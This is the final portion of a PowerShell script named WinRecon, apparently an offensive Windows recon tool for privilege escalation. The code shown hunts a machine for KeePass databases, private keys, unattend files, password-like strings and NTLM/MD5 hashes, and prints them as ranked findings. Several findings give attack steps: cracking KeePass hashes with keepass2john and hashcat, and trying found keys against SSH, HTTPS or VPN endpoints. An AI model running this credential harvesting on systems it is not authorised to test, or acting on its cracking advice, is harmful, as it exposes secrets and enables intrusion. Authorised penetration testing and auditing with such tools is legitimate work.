        $roots += @{ Path = 'C:\'; Depth = 2 }
        $roots += @{ Path = 'C:\Program Files'; Depth = 3 }
        $roots += @{ Path = 'C:\Program Files (x86)'; Depth = 3 }
    }

    $files = @(Find-InterestingFiles -Roots $roots -BaseDepth $Depth)
    if ($files.Count -eq 0) {
        Write-Line '  Nothing matching the interesting-file patterns.' 'DarkGray'
        return
    }

    $categories = @('Secrets', 'Databases', 'Archives', 'Configs', 'Scripts', 'Docs')
    foreach ($cat in $categories) {
        $items = @($files | Where-Object { $_.Category -eq $cat } | Sort-Object Modified -Descending)
        if ($items.Count -eq 0) { continue }
        Write-Sub ("{0} ({1})" -f $cat, $items.Count)
        $i = 0
        foreach ($it in $items) {
            if ($i -ge 35) {
                Write-Line ("     ... and {0} more" -f ($items.Count - 35)) 'DarkGray'
                break
            }
            Write-Line ("     {0}  [{1}]" -f $it.FullName, (Format-Size $it.Size))
            $i++
        }
    }

    # Highlights -> findings
    $keepass = @($files | Where-Object { $_.Name -match '(?i)\.kdbx?$' })
    foreach ($k in ($keepass | Select-Object -First 5)) {
        Add-Finding 'HIGH' "KeePass database: $($k.FullName)" 'Extract hash: keepass2john <file> > hash.txt ; hashcat -m 13400'
    }
    $keys = @($files | Where-Object {
        $_.Name -match '(?i)^id_(rsa|dsa|ecdsa|ed25519)$' -or $_.Category -eq 'Secrets' -and $_.Name -match '(?i)\.(pem|ppk|pfx|p12|key)$'
    })
    foreach ($k in ($keys | Select-Object -First 5)) {
        Add-Finding 'HIGH' "Private key material: $($k.FullName)" 'Try it against SSH/HTTPS/VPN endpoints.'
    }
    $unattend = @($files | Where-Object { $_.Name -match '(?i)(unattend|sysprep).*\.(xml|inf|txt)$' })
    foreach ($u in ($unattend | Select-Object -First 3)) {
        Add-Finding 'MEDIUM' "Unattend/sysprep file found: $($u.FullName)" 'Often contains local admin passwords in cleartext or base64.'
    }
    $backups = @($files | Where-Object { $_.Category -eq 'Archives' -and $_.FullName -match '(?i)(wwwroot|inetpub|xampp|wamp|backup)' })
    if ($backups.Count -gt 0) {
        Add-Finding 'MEDIUM' "Backup archives in web/staging roots ($($backups.Count))" 'May contain source, configs or database dumps with credentials.'
    }

    # Password-like strings in text configs
    if ($script:FullMode) {
        Write-Sub 'Password-like strings in readable files'
        $textFiles = @($files | Where-Object {
            $_.Size -lt 1048576 -and $_.Category -in @('Configs', 'Scripts', 'Docs', 'Secrets')
        } | Sort-Object Modified -Descending | Select-Object -First 250)
        $pat = '(?i)(pass(word|wd|phrase)?|pwd|secret|api[_-]?key|access[_-]?key|token|connectionstring)\s*[:=]\s*["'']?([^\s"'']{4,})'
        $hitsCount = 0
        foreach ($f in $textFiles) {
            if ($hitsCount -ge 40) { break }
            # ConsoleHost_history.txt is handled by the PowerShell-history section above.
            if ($f.Name -ieq 'ConsoleHost_history.txt') { continue }
            $ext = [System.IO.Path]::GetExtension($f.Name).ToLowerInvariant()
            if (@('.pfx', '.p12', '.ppk', '.kdbx', '.key', '.pem') -contains $ext) { continue }
            $lines = @()
            try { $lines = @(Get-Content -LiteralPath $f.FullName -TotalCount 400 -ErrorAction Stop) } catch { continue }
            $ln = 0
            foreach ($l in $lines) {
                $ln++
                if (-not $l -or $l.Length -gt 500) { continue }
                if ($l -match $pat) {
                    Write-Line ("     {0}:{1}  {2}" -f $f.FullName, $ln, $l.Trim()) 'DarkYellow'
                    $hitsCount++
                    if ($hitsCount -ge 40) { break }
                    continue
                }
                $toks = @($l -split '\s+')
                $pw = @($toks | Where-Object { Test-PasswordLikeToken $_ })
                $hashes = @($toks | Where-Object { $_ -match '^[0-9a-fA-F]{32}$' })
                if ($pw.Count -gt 0 -or $hashes.Count -gt 0) {
                    Write-Line ("     {0}:{1}  {2}" -f $f.FullName, $ln, $l.Trim()) 'DarkYellow'
                    foreach ($t in $pw) {
                        Add-Finding 'HIGH' 'Possible password-like token in file' "$($f.FullName):$ln :: $t"
                    }
                    foreach ($h in $hashes) {
                        Add-Finding 'HIGH' 'Possible NTLM/MD5 hash in file' "$($f.FullName):$ln :: $h"
                    }
                    $hitsCount++
                    if ($hitsCount -ge 40) { break }
                }
            }
        }
        if ($hitsCount -eq 0) { Write-Line '     no obvious credentials' 'DarkGray' }
        else { Add-Finding 'HIGH' "Password-like strings in files ($hitsCount matches)" 'Review the matches above.' }
    }
}

# ---------------------------------------------------------------------------
# Section: Summary
# ---------------------------------------------------------------------------
function Invoke-Summary {
    Write-Section 'Findings summary'

    $order = @{ 'CRITICAL' = 0; 'HIGH' = 1; 'MEDIUM' = 2; 'LOW' = 3; 'INFO' = 4 }
    $sorted = @($script:Findings | Sort-Object -Property @{ Expression = { $order[$_.Severity] } }, Title)

    $counts = @{}
    foreach ($sev in @('CRITICAL', 'HIGH', 'MEDIUM', 'LOW', 'INFO')) {
        $counts[$sev] = @($script:Findings | Where-Object { $_.Severity -eq $sev }).Count
    }

    if ($script:UseColor) {
        Write-Host '  ' -NoNewline
        $badges = @(
            @{ Label = 'CRIT'; Count = $counts['CRITICAL']; Fg = 'White'; Bg = 'DarkRed' },
            @{ Label = 'HIGH'; Count = $counts['HIGH'];     Fg = 'Black'; Bg = 'Red' },
            @{ Label = 'MED';  Count = $counts['MEDIUM'];   Fg = 'Black'; Bg = 'Yellow' },
            @{ Label = 'LOW';  Count = $counts['LOW'];      Fg = 'Black'; Bg = 'DarkYellow' },
            @{ Label = 'INFO'; Count = $counts['INFO'];     Fg = 'Gray';  Bg = $null }
        )
        foreach ($b in $badges) {
            $txt = " {0} {1} " -f $b.Label, $b.Count
            if ($b.Bg) { Write-Host $txt -NoNewline -ForegroundColor $b.Fg -BackgroundColor $b.Bg }
            else { Write-Host $txt -NoNewline -ForegroundColor $b.Fg }
            Write-Host ' ' -NoNewline
        }
        Write-Host ''
    } else {
        Write-Line ("  Summary: CRIT={0} HIGH={1} MED={2} LOW={3} INFO={4}" -f $counts['CRITICAL'], $counts['HIGH'], $counts['MEDIUM'], $counts['LOW'], $counts['INFO']) 'Cyan'
    }

    if ($sorted.Count -eq 0) {
        Write-Line '  No quick wins found by WinRecon. Review the sections above manually.' 'Green'
    } else {
        $current = ''
        foreach ($f in $sorted) {
            if ($f.Severity -ne $current) {
                $current = $f.Severity
                $fg = 'Gray'; $bg = 'DarkGray'
                switch ($current) {
                    'CRITICAL' { $fg = 'White'; $bg = 'DarkRed' }
                    'HIGH'     { $fg = 'Black'; $bg = 'Red' }
                    'MEDIUM'   { $fg = 'Black'; $bg = 'Yellow' }
                    'LOW'      { $fg = 'Black'; $bg = 'DarkYellow' }
                    default    { $fg = 'White'; $bg = 'DarkGray' }
                }
                Write-Line ''
                Write-Banner ("{0} ({1})" -f $current, $counts[$current]) $fg $bg
            }
            $titleColor = switch ($f.Severity) {
                'CRITICAL' { 'White' }
                'HIGH'     { 'Red' }
                'MEDIUM'   { 'Yellow' }
                'LOW'      { 'DarkYellow' }
                default    { 'Gray' }
            }
            Write-Line ("    - " + $f.Title) $titleColor
            if ($f.Detail) { Write-Line ("        " + $f.Detail) 'DarkGray' }
        }
    }

    $top = @($script:Findings | Where-Object { $_.Severity -eq 'CRITICAL' -or $_.Severity -eq 'HIGH' } | Select-Object -First 5)
    Write-Line ''
    if ($top.Count -gt 0) {
        Write-Banner 'TOP 5 ACTIONS' 'Black' 'DarkYellow'
        $n = 1
        foreach ($f in $top) {
            $c = if ($f.Severity -eq 'CRITICAL') { 'White' } else { 'Red' }
            Write-Line ("   {0}. [{1}] {2}" -f $n, $f.Severity, $f.Title) $c
            if ($f.Detail) { Write-Line ("      -> " + $f.Detail) 'DarkGray' }
            $n++
        }
    } else {
        Write-Line '  No CRITICAL/HIGH findings - review MEDIUM/LOW manually.' 'Green'
    }

    Write-Line ''
    Write-Line ('-' * 78) 'DarkGray'
    $elapsed = $script:Stopwatch.Elapsed
    Write-Line ("  Done in {0:N1}s   |   {1} critical, {2} high, {3} medium, {4} low, {5} info" -f `
        $elapsed.TotalSeconds, $counts['CRITICAL'], $counts['HIGH'], $counts['MEDIUM'], $counts['LOW'], $counts['INFO']) 'Cyan'
    Write-Line '  Reminder: cross-check manually. Not every finding is exploitable.' 'DarkGray'
}

# ---------------------------------------------------------------------------
# Main
# ---------------------------------------------------------------------------
Write-Line ''
Write-Line ('=' * 78) 'DarkCyan'
Write-Banner (" WINRECON v{0}  -  focused Windows recon" -f $script:Version) 'Black' 'Cyan'
Write-Line ('=' * 78) 'DarkCyan'
Write-Legend

Invoke-Context
Invoke-Privileges
Invoke-UsersAndGroups
Invoke-SystemDefences
Invoke-Software
Invoke-Services
Invoke-Tasks
Invoke-Autoruns
Invoke-Credentials
Invoke-Network
Invoke-Writable
if (-not $NoFiles) { Invoke-FileHunt }
Invoke-Summary

if ($OutFile) {
    try {
        $reportPath = [System.IO.Path]::GetFullPath([string]$OutFile)
        $reportDir = [System.IO.Path]::GetDirectoryName($reportPath)
        if ($reportDir -and -not [System.IO.Directory]::Exists($reportDir)) {
            [void][System.IO.Directory]::CreateDirectory($reportDir)
        }
        [System.IO.File]::WriteAllLines($reportPath, $script:Log, [System.Text.UTF8Encoding]::new($false))
        Write-Line ''
        Write-Line ("  Report written to: {0}" -f $reportPath) 'Green'
    } catch {
        Write-Line ("  Could not write report: {0}" -f $_.Exception.Message) 'Red'
    }
}
